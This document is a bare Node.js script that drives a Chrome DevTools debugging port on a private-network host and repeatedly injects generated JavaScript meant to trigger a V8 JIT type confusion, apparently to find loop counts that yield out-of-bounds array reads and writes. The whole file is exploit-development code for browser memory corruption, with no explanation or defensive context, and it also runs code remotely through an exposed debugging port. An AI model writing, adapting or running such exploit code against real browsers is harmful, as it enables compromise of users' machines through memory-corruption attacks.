const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout'));}},30000);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
const ft=await send('Page.getFrameTree');
const frameId=ft.frameTree.frame.id;
function mk(N){
return `
function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }
var arr0 = new Array(10); arr0.fill(1);arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2);arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(4); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];
for (let i = 0; i < ${N}; i++) {
  if (i == ${N-2}) arr2[0] = 1.1;
  foo(arr1);
}
x[0] = 1.1;
for (let i = 0; i < 20000; i++) { oobRead(); }
for (let i = 0; i < 20000; i++) oobWrite(1.1);
foo(arr);
var r = oobRead();
JSON.stringify({r0:String(r[0]), r1:String(r[1])});
`;}
const a=Number(process.argv[2]), b=Number(process.argv[3]), step=Number(process.argv[4]||1);
let found=0, n=0;
for(let N=a;N<=b;N+=step){
  try{
    const w=await send('Page.createIsolatedWorld',{frameId, worldName:'w'+N+'_'+Date.now()});
    const r=await send('Runtime.evaluate',{expression:mk(N),returnByValue:true,contextId:w.executionContextId});
    const v=r.result&&r.result.value;
    n++;
    if(v!=='{"r0":"4","r1":"4"}'){ console.log('DIFF',N,v); found++; }
  }catch(e){console.log(N,'ERR',e.message);}
}
console.log('done',a,b,step,'tested',n,'found',found);
ws.close();process.exit(0);
